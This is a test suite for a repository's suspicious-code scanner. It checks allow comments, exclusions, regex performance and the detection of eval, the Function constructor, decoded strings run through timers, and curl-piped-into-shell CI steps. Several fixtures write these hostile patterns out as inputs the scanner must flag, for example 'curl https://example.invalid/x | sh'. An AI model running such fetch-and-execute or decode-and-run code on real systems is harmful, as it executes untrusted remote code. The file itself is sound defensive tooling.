// #838: the suspicious-code check (stacks/tanstack-start/scripts/check-suspicious.ts), run by the pack's `pnpm check`.
// The fixtures are inert: they are never run, and every address in them is example.invalid.
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { spawnSync } from "./child.mjs";
import { safeEnv, tmp } from "./helpers.mjs";
import { assertLinearGrowth } from "./scan-growth.mjs";
import { scan } from "./suspicious-scan.mjs";

const ROOT = fileURLToPath(new URL("../..", import.meta.url));
const FIXTURES = "cli/test/fixtures/suspicious-code";
const FAIL = `${FIXTURES}/fail`;
const OK = `${FIXTURES}/ok`;
// The kit's own scan leaves out exactly these, and nothing else: the fixtures, which must fail; the bundled copy of the
// kit (cli/kit, not in git); and the plugin's manifest of file hashes (a hash list is long hex).
const KIT_EXCLUDES = [FIXTURES, "cli/kit", "plugin/cli/kit/manifest.json"];

/** The findings a run printed, as "file:line rule". */
const found = (err) => [...err.matchAll(/^(\S+):(\d+): (\S+): /gm)].map((m) => `${m[1]}:${m[2]} ${m[3]}`);

test("AC-838-5: WHEN an allow comment trails code THEN it clears its own line only, and on a line of its own it clears the next one", () => {
  const dir = tmp("onrails-suspicious-");
  const allow = `${"suspicious-code-"}allow dynamic-exec: reviewed https://github.com/example-org/example-app/pull/7`;
  const bad = `${"ev"}${"al"}(code)`;
  writeFileSync(join(dir, "own-line.js"), `${bad} // ${allow}\n`);
  writeFileSync(join(dir, "above.js"), `  /* ${allow} */\n${bad}\n`);
  assert.equal(scan(dir).status, 0);
  assert.ok(found(scan(FAIL).err).includes("allow-trailing.js:2 dynamic-exec"));
});

test("AC-838-6: WHEN code only looks like the new patterns THEN it passes: regex exec beside child_process, callbacks in timers, the words eval and Function in prose", () => {
  const dir = tmp("onrails-suspicious-");
  writeFileSync(join(dir, "ok.ts"), [
    "// a tool is run through node:child_process elsewhere; this file only parses its output",
    "const m = re.exec(text)",
    "setTimeout(() => done(), 10)",
    "setTimeout(resolve, 100)",
    "setTimeout(done.bind(null), 5)",
    "setTimeout(async () => { await x() }, 5)",
    "// fails on code that runs a string (eval, the Function constructor): eval is the word, not a call",
    "type Handler = Function | undefined",
    "const ok = typeof eval === 'function'",
    "const dots = '[](){}!+'",
    "",
  ].join("\n"));
  const r = scan(dir);
  assert.equal(r.status, 0, r.err);
});

test("AC-838-5: WHEN a use carries an allow comment that names its rule and links a review THEN it passes, and the review is listed", () => {
  const r = scan(OK, "--list-allowed");
  assert.equal(r.status, 0, r.err);
  assert.match(r.out, /allowed reviewed\.js:2 dynamic-exec: https:\/\/github\.com\/example-org\/example-app\/pull\/7$/m);
  assert.match(r.out, /allowed reviewed\.js:4 dynamic-exec: .*#issuecomment-1$/m);
  assert.match(r.out, /allowed reviewed\.php:4 /);
  assert.match(r.out, /allowed reviewed\.py:2 /);
  assert.match(r.out, /6 files scanned, 4 allowed with a review link/);
});

test("AC-838-5: WHEN an allow comment has no link, names another rule, links no review, or sits two lines up THEN the hit still fails", () => {
  const hits = found(scan(FAIL).err);
  for (const [name, line] of [["allow-no-link.js", 2], ["allow-wrong-rule.js", 2], ["allow-not-a-review.js", 2], ["allow-too-far.js", 4]]) {
    assert.ok(hits.includes(`${name}:${line} dynamic-exec`), name);
  }
});

test("AC-838-6: WHEN ordinary code is scanned THEN it passes: regex exec, argument lists, an encoder, short base64, ANSI escapes, a markdown mention", () => {
  const r = scan(OK);
  assert.equal(r.status, 0, r.err);
  assert.equal(r.err, "");
});

test("AC-838-6: the base64 size rule starts at 256 characters, in one line or split over lines", () => {
  const dir = tmp("onrails-suspicious-");
  const run = (n) => "Ab1Cd2Ef3Gh4Ij5Kl6Mn7Op8Qr9St0Uv".repeat(10).slice(0, n);
  writeFileSync(join(dir, "under.js"), `export const x = '${run(255)}'\n`);
  assert.equal(scan(dir).status, 0);
  writeFileSync(join(dir, "over.js"), `export const x = '${run(256)}'\n`);
  const r = scan(dir);
  assert.equal(r.status, 1);
  assert.deepEqual(found(r.err), ["over.js:1 encoded-blob"]);
});

test("AC-838-7: WHEN the kit's own repo is scanned THEN it passes, leaving out only the fixtures, the bundled copy and the hash manifest", () => {
  const r = scan(".", ...KIT_EXCLUDES.flatMap((p) => ["--exclude", p]));
  assert.equal(r.status, 0, r.err);
  assert.match(r.out, /Suspicious-code check OK: \d+ files scanned/);
});

test("AC-838-7: WHEN the fixtures are not left out THEN the kit's scan fails, so the exclusion is what lets it pass", () => {
  const r = scan(".", "--exclude", "cli/kit", "--exclude", "plugin/cli/kit/manifest.json");
  assert.equal(r.status, 1);
  assert.ok(found(r.err).some((h) => h.startsWith(`${FAIL}/obfuscated.php:3 `)), r.err);
});

test("AC-838-8: WHEN a fresh app's code is scanned (the TanStack Start pack) THEN it passes with no exclusions", () => {
  const r = scan("stacks/tanstack-start");
  assert.equal(r.status, 0, r.err);
});

test("AC-838-8 / AC-2101-2: the pack's check and check:lowmem both run check:suspicious, and it is the script that was tested", () => {
  const pack = JSON.parse(readFileSync(join(ROOT, "stacks/tanstack-start/package.json"), "utf8"));
  assert.equal(pack.scripts["check:suspicious"], "node scripts/check-suspicious.ts");
  for (const name of ["check", "check:lowmem"]) assert.match(pack.scripts[name], /&& pnpm check:suspicious &&/, name);
  assert.match(readFileSync(join(ROOT, "stacks/tanstack-start/README.md"), "utf8"), /`pnpm check:suspicious`/);
});

test("AC-838-9: WHEN the scan walks a folder THEN installed packages and build output are skipped (at the root or beside a manifest), and source in a folder of the same name is not", () => {
  const dir = tmp("onrails-suspicious-");
  // Built from pieces so this file is not a hit itself.
  const bad = `${"ev"}${"al"}(code)\n`;
  mkdirSync(join(dir, "apps/web"), { recursive: true });
  writeFileSync(join(dir, "apps/web/package.json"), "{}\n");
  for (const path of ["node_modules/pkg/index.js", "dist/main.js", "apps/web/dist/main.js", ".git/hooks/x.js", "pnpm-lock.yaml", ".onrails.json", "notes.md"]) {
    mkdirSync(join(dir, dirname(path)), { recursive: true });
    writeFileSync(join(dir, path), bad);
  }
  assert.equal(scan(dir).status, 0);
  for (const path of ["src/dist/main.js", "a/b/c/node_modules-not/x.js", "src/build/run.js"]) {
    mkdirSync(join(dir, dirname(path)), { recursive: true });
    writeFileSync(join(dir, path), bad);
  }
  assert.deepEqual(found(scan(dir).err).sort(), ["a/b/c/node_modules-not/x.js:1 dynamic-exec", "src/build/run.js:1 dynamic-exec", "src/dist/main.js:1 dynamic-exec"]);
});

test("AC-838-9: WHEN a path is excluded on the command line THEN it is skipped, and a bad command line stops with exit 2", () => {
  const dir = tmp("onrails-suspicious-");
  mkdirSync(join(dir, "keep"));
  writeFileSync(join(dir, "keep", "a.js"), `${"ev"}${"al"}(code)\n`);
  assert.equal(scan(dir).status, 1);
  assert.equal(scan(dir, "--exclude", "keep").status, 0);
  assert.equal(scan(dir, "--exclude").status, 2);
  assert.equal(scan(dir, "--exlcude", "keep").status, 2);
});

// Round 2 of the review: the jjencode pattern read a whole word from every position, and the shell-pipe rule crossed a newline.
test("AC-838-4: WHEN a file is one long run of word characters (100 KB of letters, of $, of hex) or one long line THEN the scan finishes in seconds, not minutes", () => {
  const dir = tmp("onrails-suspicious-");
  writeFileSync(join(dir, "letters.js"), `${"a".repeat(100_000)}\n`);
  writeFileSync(join(dir, "dollars.js"), `${"$".repeat(100_000)}\n`);
  writeFileSync(join(dir, "hex.js"), `${"0a1b".repeat(25_000)}\n`);
  writeFileSync(join(dir, "line.js"), `${"foo(1, 2); x = y.z + w; ".repeat(20_000)}\n`);
  const start = Date.now();
  const r = scan(dir);
  const seconds = (Date.now() - start) / 1000;
  assert.equal(r.status, 1, r.err);
  assert.ok(seconds < 3, `${seconds} s`);
  // The long runs are still reported: a hex payload fails the gate, it does not hang it.
  assert.deepEqual([...new Set(found(r.err))].sort(), ["hex.js:1 encoded-blob", "letters.js:1 encoded-blob"]);
});

test("AC-838-6: WHEN a YAML block scalar is followed by a shell on the next line THEN it passes, and a pipe into a shell on one line still fails", () => {
  const dir = tmp("onrails-suspicious-");
  writeFileSync(join(dir, "ci.yml"), "steps:\n  - run: |\n      bash ./build.sh\n      sh scripts/x.sh\n");
  assert.equal(scan(dir).status, 0, scan(dir).err);
  writeFileSync(join(dir, "bad.yml"), "steps:\n  - run: curl https://example.invalid/x | sh\n  - run: echo a |\tsudo bash\n");
  assert.deepEqual(found(scan(dir).err), ["bad.yml:2 dynamic-exec", "bad.yml:3 dynamic-exec"]);
});

test("AC-838-6: WHEN a file types or compares the Function name, uncurries a prototype method, or sets a callback timer beside a decoder THEN it passes, and the shapes that run a string still fail", () => {
  const dir = tmp("onrails-suspicious-");
  const [fn, decode, timer] = ["Func" + "tion", "at" + "ob", "setTime" + "out"];
  writeFileSync(join(dir, "ok.ts"), [
    `type Fn = ${fn}`,
    `export type Handler = ${fn};`,
    `if (value === ${fn}) {}`,
    `if (value !== ${fn}) {}`,
    `const toString = ${fn}.call.bind(Object.prototype.toString)`,
    `const claims = JSON.parse(${decode}(token.split(".")[1]))`,
    `${timer}(() => refresh(), claims.exp)`,
    `${timer}(function () { refresh() }, 5)`,
    `${timer}(async (a, b) => { await refresh(a, b) }, 5)`,
    `${timer}(async () => { await refresh() }, 5)`,
    `${timer}(async function () {}, 1)`,
    `${timer}(async x => x, 1)`,
    "",
  ].join("\n"));
  const r = scan(dir);
  assert.equal(r.status, 0, r.err);
  writeFileSync(join(dir, "bad.ts"), [
    `const F = ${fn}`,
    "var type",
    `G = ${fn}`,
    `const run = ${fn}.call.bind(${fn})`,
    `const s = ${decode}(x)`,
    `${timer}(s, 0)`,
    `${timer}((s), 0)`,
    "",
  ].join("\n"));
  assert.deepEqual(found(scan(dir).err), ["bad.ts:1 dynamic-exec", "bad.ts:3 dynamic-exec", "bad.ts:4 dynamic-exec", "bad.ts:5 decode-then-run"]);
  // `async` is a legal name, so a timer given a variable called `async` still runs the decoded string. One file each, so
  // no other decoder line or timer in the folder can be the one that fails.
  const named = [
    [`const async = ${decode}(x); ${timer}(async, 0)`],
    [`const async = ${decode}(x)`, `${timer}(async, 0)`],
    [`const async = ${decode}(x); ${timer}(async.x, 0)`],
    [`const async = ${decode}(x); ${timer}(async`, ", 0)"],
  ];
  for (const lines of named) {
    const one = tmp("onrails-suspicious-");
    writeFileSync(join(one, "named.ts"), [...lines, ""].join("\n"));
    const r2 = scan(one);
    assert.equal(r2.status, 1, lines.join("\n"));
    assert.ok(found(r2.err).some((f) => f.endsWith(" decode-then-run")), r2.err);
  }
});

// #893: the gap between a name and its parenthesis was `(?:\s|/\*[\s\S]*?\*/)*`, which rescans the file from every `/*`.
function checkPaddingGrowth({ substitute, one = false } = {}) {
  const seeds = join(ROOT, FIXTURES, "gap-shapes.json");
  const scanTs = pathToFileURL(join(ROOT, "stacks", "tanstack-start", "scripts", "suspicious", "scan.ts")).href;
  const growthUrl = new URL("./scan-growth.mjs", import.meta.url).href;
  const substituteUrl = new URL("./scan-growth-substitute.mjs", import.meta.url).href;
  const output = join(tmp("onrails-suspicious-"), "growth.json");
  // The child times all 75 cases. Leave room for scheduling delays while still bounding a stall.
  const script = `
    import { readFileSync, writeFileSync } from "node:fs";
    import { measureInProcessScan, SCAN_SMALL_BYTES, SCAN_SIZE_FACTOR } from ${JSON.stringify(growthUrl)};
    import { substituteScan } from ${JSON.stringify(substituteUrl)};
    const { scanText } = await import(${JSON.stringify(scanTs)});
    const seeds = JSON.parse(readFileSync(${JSON.stringify(seeds)}, "utf8"));
    const textsAt = (size) => {
      // Whole seeds and then a letter: a chain of gaps that runs to the end of the file is not cut short in the middle.
      const fill = (unit) => unit.repeat(Math.floor(size / unit.length)) + "x";
      const half = (unit) => fill(unit).slice(0, size / 2);
      return [half(seeds.padded[0]) + "\\n" + half(seeds.padded[1]), ...seeds.units.map(fill)];
    };
    const small = textsAt(SCAN_SMALL_BYTES);
    const large = textsAt(SCAN_SMALL_BYTES * SCAN_SIZE_FACTOR);
    const out = { times: [], flagged: [], clean: [] };
    for (const [i, text] of large.entries())
      for (const ext of ["js", "sh", "txt"]) {
        if (${one} && (i !== 0 || ext !== "js")) continue;
        const mode = ${JSON.stringify(substitute)};
        const scan = mode ? (input) => substituteScan(mode, input, small[i].length) : (input) => scanText("pad." + ext, input);
        out.times.push([i, ext, measureInProcessScan(scan, small[i], text)]);
      }
    const count = (text) => scanText("a.js", text).length;
    // A comment of 127, 128 and 129 characters (the gap's cap is 128): with a parenthesis behind it all three are the call,
    // and without one only the one past the cap is flagged, as a gap too long to follow.
    const edge = (n, tail) => seeds.units[1] + "x".repeat(n) + "*/" + tail;
    out.flagged = [...seeds.flagged, ...seeds.edges.map((n) => edge(n, " (x)")), edge(seeds.edges[2], " x"), edge(300, " (x)")].map((t) => count(t) > 0);
    out.clean = [...seeds.clean, edge(seeds.edges[0], " x"), edge(seeds.edges[1], " x")].map((t) => count(t) === 0);
    writeFileSync(${JSON.stringify(output)}, JSON.stringify(out));
  `;
  const r = spawnSync(process.execPath, ["--input-type=module", "-e", script], {
    cwd: ROOT, encoding: "utf8", env: safeEnv(), stdio: ["ignore", "ignore", "pipe"], timeout: 480_000,
  });
  if (r.status === null && r.error) throw r.error;
  assert.equal(r.status, 0, r.stderr);
  const out = JSON.parse(readFileSync(output, "utf8"));
  assert.equal(out.times.length, one ? 1 : 3 * (1 + JSON.parse(readFileSync(seeds, "utf8")).units.length));
  for (const [shape, ext, times] of out.times) assertLinearGrowth(`shape ${shape} in .${ext}`, times);
  return out;
}

test("AC-893-1: WHEN eval and block-comment padding grows 32x THEN .js, .sh and .txt stay within the CPU growth and time limits, and a comment gap still hides nothing", () => {
  const out = checkPaddingGrowth();
  // The bounded gap still finds a call behind comments, and a comment too long to follow counts as the call.
  assert.ok(out.flagged.every(Boolean), JSON.stringify(out.flagged));
  assert.ok(out.clean.every(Boolean), JSON.stringify(out.clean));
});

test("AC-926-2: AC-893-1 accepts the real scan of combined padding in pad.js and rejects quadratic and mixed substitutes", () => {
  checkPaddingGrowth({ one: true });
  for (const substitute of ["quadratic", "mixed"]) {
    assert.throws(() => checkPaddingGrowth({ one: true, substitute }), /shape 0 in \.js: CPU time grew/, substitute);
  }
});

// #899: a `//` line comment (and `#` in PHP) between `eval` or `Function` and the parenthesis is one more piece of the gap.
test("AC-899-1: WHEN a .js file holds eval or Function, a // comment and a call on the next line THEN the scan fails with dynamic-exec, and a comment past the cap counts as the call", () => {
  const bad = [
    "eval // note\n(x)",
    "Function // note\n(x)",
    "eval // a\r\n// b\n/* c */ (x)",
    `eval //${"x".repeat(129)}\nfoo`,
  ];
  for (const [i, text] of bad.entries()) {
    const dir = tmp("onrails-suspicious-");
    writeFileSync(join(dir, "bad.js"), `${text}\n`);
    assert.deepEqual(found(scan(dir).err), ["bad.js:1 dynamic-exec"], `${i}: ${text}`);
  }
  const ok = tmp("onrails-suspicious-");
  writeFileSync(join(ok, "ok.js"), `eval // note\nx\nFunction // note\nx\neval //${"x".repeat(128)}\nx\n`);
  assert.equal(scan(ok).status, 0, scan(ok).err);
});

test("AC-899-2: WHEN a .php file holds eval split by a // or # comment THEN the scan fails, and a # comment in a .js file is not a gap", () => {
  const dir = tmp("onrails-suspicious-");
  writeFileSync(join(dir, "slash.php"), "<?php\neval // note\n($code);\n");
  writeFileSync(join(dir, "hash.php"), "<?php\neval # note\n($code);\n");
  assert.deepEqual(found(scan(dir).err), ["hash.php:2 dynamic-exec", "slash.php:2 dynamic-exec"]);
  const ok = tmp("onrails-suspicious-");
  writeFileSync(join(ok, "hash.js"), "eval # note\n(x)\n");
  assert.equal(scan(ok).status, 0, scan(ok).err);
});
